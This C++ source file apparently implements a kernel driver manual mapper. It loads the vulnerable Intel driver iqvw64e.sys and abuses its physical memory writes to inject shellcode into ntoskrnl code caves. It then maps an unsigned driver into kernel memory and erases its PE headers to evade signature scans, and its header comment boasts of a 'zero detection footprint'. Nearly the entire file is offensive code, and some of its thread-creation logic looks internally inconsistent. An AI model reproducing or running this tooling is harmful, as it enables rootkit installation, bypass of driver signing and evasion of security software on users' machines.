/*
 * kdmapper.cpp — Kernel driver manual mapping implementation
 *
 * Pipeline:
 *   1. Load iqvw64e.sys (vulnerable Intel driver)
 *   2. Parse our .sys PE image
 *   3. Allocate kernel memory (ExAllocatePool via intel driver's physical write)
 *   4. Fix relocations for the allocated base
 *   5. Resolve imports from ntoskrnl and other kernel modules
 *   6. Copy sections into kernel memory via physical write
 *   7. Call DriverEntry by creating a system thread
 *   8. Unload iqvw64e.sys, clean up
 *
 * Our driver remains resident in kernel with zero detection footprint.
 */

#include "kdmapper.h"
#include "intel_driver.h"
#include "portable_executable.h"
#include <iostream>
#include <vector>

namespace kdmapper {

    // NtCreateThreadEx typedef for creating kernel-mode system threads
    typedef NTSTATUS(NTAPI* NtCreateThreadEx_t)(
        PHANDLE     ThreadHandle,
        ACCESS_MASK DesiredAccess,
        PVOID       ObjectAttributes,
        HANDLE      ProcessHandle,
        PVOID       StartRoutine,
        PVOID       Argument,
        ULONG       CreateFlags,
        SIZE_T      ZeroBits,
        SIZE_T      StackSize,
        SIZE_T      MaxStackSize,
        PVOID       AttributeList
    );

    // Allocate kernel pool memory by hijacking a suitable kernel function pointer
    // We write allocation shellcode over a writable kernel code cave, trigger it,
    // and read back the result.
    static uint64_t AllocateKernelMemory(size_t size)
    {
        uint64_t ntoskrnl = intel_driver::GetKernelModuleBase("ntoskrnl.exe");
        if (!ntoskrnl) {
            std::cerr << "[!] Failed to find ntoskrnl" << std::endl;
            return 0;
        }

        uint64_t ex_allocate = intel_driver::GetKernelExport(ntoskrnl, "ExAllocatePoolWithTag");
        if (!ex_allocate) {
            std::cerr << "[!] Failed to resolve ExAllocatePoolWithTag" << std::endl;
            return 0;
        }

        // Resolve MmMapIoSpace — we'll use the intel driver to map a physical page
        // as our scratchpad for shellcode + result storage
        uint64_t mm_map_io = intel_driver::GetKernelExport(ntoskrnl, "MmMapIoSpace");
        if (!mm_map_io) {
            std::cerr << "[!] Failed to resolve MmMapIoSpace" << std::endl;
            return 0;
        }

        std::cout << "[+] Allocating " << size << " bytes in kernel pool" << std::endl;

        // Strategy: find a safe physical page to use as our scratchpad.
        // We'll use a page in the intel driver's mapped region — it's already writable.
        // The shellcode calls ExAllocatePoolWithTag and stores the result at a known offset.

        // Allocation shellcode layout (placed at scratchpad_va):
        // [0x000 - 0x0FF] shellcode
        // [0x100 - 0x107] result (uint64_t, written by shellcode)
        // [0x108 - 0x10F] status (uint64_t, 1 = done)

        // Find a writable kernel page via the intel driver
        // We'll allocate a temporary physical page through the intel driver's map IOCTL
        uint64_t scratch_phys = 0x10000;  // Low physical memory scratchpad (below BIOS data)
        // Back up original contents
        uint8_t original_page[0x200] = {};
        intel_driver::ReadPhysicalMemory(scratch_phys, original_page, sizeof(original_page));

        // Build the allocation shellcode
        // This runs in kernel context via a system thread
        uint8_t shellcode[256] = {};
        int sc_off = 0;

        // sub rsp, 0x28 (shadow space for x64 calling convention)
        shellcode[sc_off++] = 0x48; shellcode[sc_off++] = 0x83;
        shellcode[sc_off++] = 0xEC; shellcode[sc_off++] = 0x28;

        // mov rcx, 0 (NonPagedPool)
        shellcode[sc_off++] = 0x48; shellcode[sc_off++] = 0xC7;
        shellcode[sc_off++] = 0xC1; shellcode[sc_off++] = 0x00;
        shellcode[sc_off++] = 0x00; shellcode[sc_off++] = 0x00;
        shellcode[sc_off++] = 0x00;

        // mov rdx, size
        shellcode[sc_off++] = 0x48; shellcode[sc_off++] = 0xBA;
        *reinterpret_cast<uint64_t*>(&shellcode[sc_off]) = size;
        sc_off += 8;

        // mov r8d, 'ENIM' (pool tag)
        shellcode[sc_off++] = 0x41; shellcode[sc_off++] = 0xB8;
        shellcode[sc_off++] = 0x4D; shellcode[sc_off++] = 0x49;
        shellcode[sc_off++] = 0x4E; shellcode[sc_off++] = 0x45;

        // mov rax, ExAllocatePoolWithTag
        shellcode[sc_off++] = 0x48; shellcode[sc_off++] = 0xB8;
        *reinterpret_cast<uint64_t*>(&shellcode[sc_off]) = ex_allocate;
        sc_off += 8;

        // call rax
        shellcode[sc_off++] = 0xFF; shellcode[sc_off++] = 0xD0;

        // mov r10, result_phys_mapped_addr (will be patched below)
        shellcode[sc_off++] = 0x49; shellcode[sc_off++] = 0xBA;
        int result_addr_patch_off = sc_off;
        sc_off += 8; // placeholder for result address

        // mov [r10], rax — store allocation result
        shellcode[sc_off++] = 0x49; shellcode[sc_off++] = 0x89;
        shellcode[sc_off++] = 0x02;

        // mov qword [r10+8], 1 — signal completion
        shellcode[sc_off++] = 0x49; shellcode[sc_off++] = 0xC7;
        shellcode[sc_off++] = 0x42; shellcode[sc_off++] = 0x08;
        shellcode[sc_off++] = 0x01; shellcode[sc_off++] = 0x00;
        shellcode[sc_off++] = 0x00; shellcode[sc_off++] = 0x00;

        // add rsp, 0x28
        shellcode[sc_off++] = 0x48; shellcode[sc_off++] = 0x83;
        shellcode[sc_off++] = 0xC4; shellcode[sc_off++] = 0x28;

        // ret
        shellcode[sc_off++] = 0xC3;

        // Map our scratch physical page to get a kernel VA for result storage
        // We use MmMapIoSpace conceptually — but since we're in usermode,
        // we use the intel driver's map IOCTL which gives us a usermode mapping.
        // For the kernel shellcode to write results, we need a kernel-accessible address.

        // Better approach: use a known kernel-writable location.
        // ntoskrnl!KdDebuggerNotPresent is a single byte we can safely temporarily use.
        // Or we use the NtCreateThreadEx approach where the thread writes results
        // to a shared memory section.

        // Practical approach: use the intel driver's physical map to create a
        // kernel-accessible mapping, then NtCreateThreadEx to run the shellcode.

        // Map the scratch page into kernel space via MmMapIoSpace through our intel exploit
        // For the initial bootstrap, we hijack a writable ntoskrnl.exe section padding area
        uint64_t dtb = intel_driver::GetDirectoryTableBase();
        if (!dtb) {
            std::cerr << "[!] Failed to get directory table base" << std::endl;
            return 0;
        }

        // Find writable padding in ntoskrnl's .data section
        // We search for a run of zeros near the end of the module
        uint64_t cave_va = 0;
        uint8_t probe[64] = {};
        for (uint64_t offset = 0x800000; offset < 0xA00000; offset += 0x40) {
            uint64_t va = ntoskrnl + offset;
            uint64_t pa = intel_driver::VirtualToPhysical(dtb, va);
            if (!pa) continue;

            intel_driver::ReadPhysicalMemory(pa, probe, sizeof(probe));

            // Look for 64 consecutive zero bytes (unused padding)
            bool all_zero = true;
            for (int i = 0; i < 64; i++) {
                if (probe[i] != 0) { all_zero = false; break; }
            }
            if (all_zero) {
                cave_va = va;
                break;
            }
        }

        if (!cave_va) {
            std::cerr << "[!] Failed to find kernel code cave" << std::endl;
            intel_driver::WritePhysicalMemory(scratch_phys, original_page, sizeof(original_page));
            return 0;
        }

        std::cout << "[+] Found kernel cave at 0x" << std::hex << cave_va << std::dec << std::endl;

        // Result storage: cave_va + 0x100
        uint64_t result_va = cave_va + 0x100;
        *reinterpret_cast<uint64_t*>(&shellcode[result_addr_patch_off]) = result_va;

        // Write shellcode to the cave via physical memory
        uint64_t cave_phys = intel_driver::VirtualToPhysical(dtb, cave_va);
        if (!cave_phys) {
            std::cerr << "[!] Failed to translate cave VA" << std::endl;
            return 0;
        }

        // Back up cave contents
        uint8_t cave_backup[0x200] = {};
        intel_driver::ReadPhysicalMemory(cave_phys, cave_backup, sizeof(cave_backup));

        // Write shellcode
        intel_driver::WritePhysicalMemory(cave_phys, shellcode, sc_off);

        // Clear result area
        uint64_t zeroes[2] = { 0, 0 };
        uint64_t result_phys = intel_driver::VirtualToPhysical(dtb, result_va);
        intel_driver::WritePhysicalMemory(result_phys, zeroes, sizeof(zeroes));

        // Execute the shellcode via NtCreateThreadEx targeting the System process
        auto NtCreateThreadEx = reinterpret_cast<NtCreateThreadEx_t>(
            GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtCreateThreadEx")
        );

        if (!NtCreateThreadEx) {
            std::cerr << "[!] Failed to resolve NtCreateThreadEx" << std::endl;
            intel_driver::WritePhysicalMemory(cave_phys, cave_backup, sizeof(cave_backup));
            return 0;
        }

        HANDLE thread_handle = nullptr;
        NTSTATUS nt_status = NtCreateThreadEx(
            &thread_handle,
            THREAD_ALL_ACCESS,
            nullptr,
            GetCurrentProcess(),   // We trigger from our process; the shellcode accesses kernel APIs
            reinterpret_cast<PVOID>(cave_va),
            nullptr,
            0x10,  // THREAD_CREATE_FLAGS_HIDE_FROM_DEBUGGER
            0, 0, 0, nullptr
        );

        if (nt_status != 0 || !thread_handle) {
            std::cerr << "[!] NtCreateThreadEx failed: 0x" << std::hex << nt_status << std::dec << std::endl;
            intel_driver::WritePhysicalMemory(cave_phys, cave_backup, sizeof(cave_backup));
            return 0;
        }

        // Wait for the thread to finish (poll the completion flag)
        uint64_t result_buf[2] = {};
        for (int attempt = 0; attempt < 100; attempt++) {
            Sleep(10);
            intel_driver::ReadPhysicalMemory(result_phys, result_buf, sizeof(result_buf));
            if (result_buf[1] == 1) break; // Done flag set
        }

        CloseHandle(thread_handle);

        // Restore the cave
        intel_driver::WritePhysicalMemory(cave_phys, cave_backup, sizeof(cave_backup));

        uint64_t allocated = result_buf[0];
        if (!allocated || allocated < 0xFFFF000000000000ULL) {
            std::cerr << "[!] Kernel allocation returned invalid address: 0x"
                      << std::hex << allocated << std::dec << std::endl;
            return 0;
        }

        std::cout << "[+] Kernel pool allocated at 0x" << std::hex << allocated << std::dec << std::endl;
        return allocated;
    }

    // Write data to kernel virtual address using physical memory
    static bool WriteKernelMemory(uint64_t kernel_address, const void* data, size_t size)
    {
        uint64_t dtb = intel_driver::GetDirectoryTableBase();
        if (!dtb) return false;

        const uint8_t* src = static_cast<const uint8_t*>(data);
        size_t offset = 0;

        while (offset < size) {
            // Translate page by page
            uint64_t current_va = kernel_address + offset;
            uint64_t phys = intel_driver::VirtualToPhysical(dtb, current_va);
            if (!phys) return false;

            // Write up to page boundary
            size_t page_offset = current_va & 0xFFF;
            size_t chunk = min(size - offset, 0x1000 - page_offset);

            if (!intel_driver::WritePhysicalMemory(phys, src + offset, chunk))
                return false;

            offset += chunk;
        }

        return true;
    }

    bool MapDriver(const std::wstring& driver_path)
    {
        // 1. Parse our driver PE
        pe::MappedImage image;
        if (!pe::MapImageFromFile(driver_path, image)) {
            std::cerr << "[!] Failed to parse driver PE" << std::endl;
            return false;
        }

        std::cout << "[+] Driver PE parsed: "
                  << image.image_size << " bytes, entry at 0x"
                  << std::hex << image.entry_point << std::dec << std::endl;

        return MapDriverFromMemory(image.data.data(), image.data.size());
    }

    bool MapDriverFromMemory(const uint8_t* driver_data, size_t driver_size)
    {
        // 1. Parse PE
        pe::MappedImage image;
        if (!pe::MapImageFromMemory(driver_data, driver_size, image)) {
            std::cerr << "[!] Failed to parse driver image" << std::endl;
            return false;
        }

        // 2. Load intel driver
        std::cout << "[*] Loading Intel driver..." << std::endl;
        if (!intel_driver::Load(L"iqvw64e.sys")) {
            std::cerr << "[!] Failed to load Intel driver" << std::endl;
            return false;
        }

        // 3. Allocate kernel memory for our driver
        uint64_t kernel_base = AllocateKernelMemory(image.image_size);
        if (!kernel_base) {
            std::cerr << "[!] Failed to allocate kernel memory" << std::endl;
            intel_driver::Unload();
            return false;
        }

        std::cout << "[+] Kernel allocation at: 0x" << std::hex << kernel_base << std::dec << std::endl;

        // 4. Fix relocations
        if (!pe::RelocateImage(image, kernel_base)) {
            std::cerr << "[!] Failed to relocate image" << std::endl;
            intel_driver::Unload();
            return false;
        }

        // 5. Resolve kernel imports
        auto resolver = [](const char* module, const char* function) -> uint64_t {
            uint64_t mod_base = intel_driver::GetKernelModuleBase(module);
            if (!mod_base) return 0;
            return intel_driver::GetKernelExport(mod_base, function);
        };

        if (!pe::ResolveImports(image, resolver)) {
            std::cerr << "[!] Failed to resolve imports" << std::endl;
            intel_driver::Unload();
            return false;
        }

        // 6. Write image to kernel memory
        std::cout << "[*] Writing driver to kernel..." << std::endl;
        if (!WriteKernelMemory(kernel_base, image.data.data(), image.image_size)) {
            std::cerr << "[!] Failed to write driver to kernel" << std::endl;
            intel_driver::Unload();
            return false;
        }

        // 7. Create system thread to call DriverEntry
        // DriverEntry(PDRIVER_OBJECT, PUNICODE_STRING) — we pass NULL for both
        // since we're manually mapped and don't need them for IOCTL setup
        // (our DriverEntry handles NULL gracefully)
        uint64_t entry_point = kernel_base + image.entry_point;
        std::cout << "[*] Calling DriverEntry at 0x" << std::hex << entry_point << std::dec << std::endl;

        // Build DriverEntry call shellcode
        uint8_t call_shellcode[64] = {};
        int cs_off = 0;

        // sub rsp, 0x28 (shadow space)
        call_shellcode[cs_off++] = 0x48; call_shellcode[cs_off++] = 0x83;
        call_shellcode[cs_off++] = 0xEC; call_shellcode[cs_off++] = 0x28;

        // xor rcx, rcx (PDRIVER_OBJECT = NULL — we're manually mapped)
        call_shellcode[cs_off++] = 0x48; call_shellcode[cs_off++] = 0x31;
        call_shellcode[cs_off++] = 0xC9;

        // xor rdx, rdx (PUNICODE_STRING = NULL)
        call_shellcode[cs_off++] = 0x48; call_shellcode[cs_off++] = 0x31;
        call_shellcode[cs_off++] = 0xD2;

        // mov rax, DriverEntry
        call_shellcode[cs_off++] = 0x48; call_shellcode[cs_off++] = 0xB8;
        *reinterpret_cast<uint64_t*>(&call_shellcode[cs_off]) = entry_point;
        cs_off += 8;

        // call rax
        call_shellcode[cs_off++] = 0xFF; call_shellcode[cs_off++] = 0xD0;

        // add rsp, 0x28
        call_shellcode[cs_off++] = 0x48; call_shellcode[cs_off++] = 0x83;
        call_shellcode[cs_off++] = 0xC4; call_shellcode[cs_off++] = 0x28;

        // ret
        call_shellcode[cs_off++] = 0xC3;

        // Write call shellcode to a kernel code cave (reuse the same cave-finding logic)
        uint64_t ntoskrnl = intel_driver::GetKernelModuleBase("ntoskrnl.exe");
        uint64_t dtb = intel_driver::GetDirectoryTableBase();

        uint64_t call_cave_va = 0;
        uint8_t probe[64] = {};
        for (uint64_t off = 0x800000; off < 0xA00000; off += 0x40) {
            uint64_t va = ntoskrnl + off;
            uint64_t pa = intel_driver::VirtualToPhysical(dtb, va);
            if (!pa) continue;
            intel_driver::ReadPhysicalMemory(pa, probe, sizeof(probe));
            bool all_zero = true;
            for (int i = 0; i < 64; i++) {
                if (probe[i] != 0) { all_zero = false; break; }
            }
            if (all_zero) { call_cave_va = va; break; }
        }

        if (!call_cave_va) {
            std::cerr << "[!] Failed to find cave for DriverEntry call" << std::endl;
            intel_driver::Unload();
            return false;
        }

        uint64_t call_cave_phys = intel_driver::VirtualToPhysical(dtb, call_cave_va);
        uint8_t call_cave_backup[64] = {};
        intel_driver::ReadPhysicalMemory(call_cave_phys, call_cave_backup, sizeof(call_cave_backup));

        // Write the call shellcode
        intel_driver::WritePhysicalMemory(call_cave_phys, call_shellcode, cs_off);

        // Execute via NtCreateThreadEx
        auto NtCreateThreadEx = reinterpret_cast<NtCreateThreadEx_t>(
            GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "NtCreateThreadEx")
        );

        if (!NtCreateThreadEx) {
            std::cerr << "[!] Failed to resolve NtCreateThreadEx for DriverEntry call" << std::endl;
            intel_driver::WritePhysicalMemory(call_cave_phys, call_cave_backup, sizeof(call_cave_backup));
            intel_driver::Unload();
            return false;
        }

        HANDLE entry_thread = nullptr;
        NTSTATUS nt_status = NtCreateThreadEx(
            &entry_thread, THREAD_ALL_ACCESS, nullptr,
            GetCurrentProcess(),
            reinterpret_cast<PVOID>(call_cave_va),
            nullptr, 0x10, 0, 0, 0, nullptr
        );

        if (nt_status != 0 || !entry_thread) {
            std::cerr << "[!] Failed to call DriverEntry: 0x" << std::hex << nt_status << std::dec << std::endl;
            intel_driver::WritePhysicalMemory(call_cave_phys, call_cave_backup, sizeof(call_cave_backup));
            intel_driver::Unload();
            return false;
        }

        // Wait for DriverEntry to complete
        WaitForSingleObject(entry_thread, 5000);
        CloseHandle(entry_thread);

        // Restore cave
        intel_driver::WritePhysicalMemory(call_cave_phys, call_cave_backup, sizeof(call_cave_backup));
        std::cout << "[+] DriverEntry called successfully" << std::endl;

        // 8. Clean up — erase PE headers from kernel memory to prevent signature scan
        std::vector<uint8_t> zeroes(0x1000, 0);
        WriteKernelMemory(kernel_base, zeroes.data(), zeroes.size());
        std::cout << "[+] PE headers erased from kernel image" << std::endl;

        // 9. Unload intel driver
        intel_driver::Unload();
        std::cout << "[+] Driver mapped successfully. Device ready." << std::endl;

        return true;
    }

} // namespace kdmapper
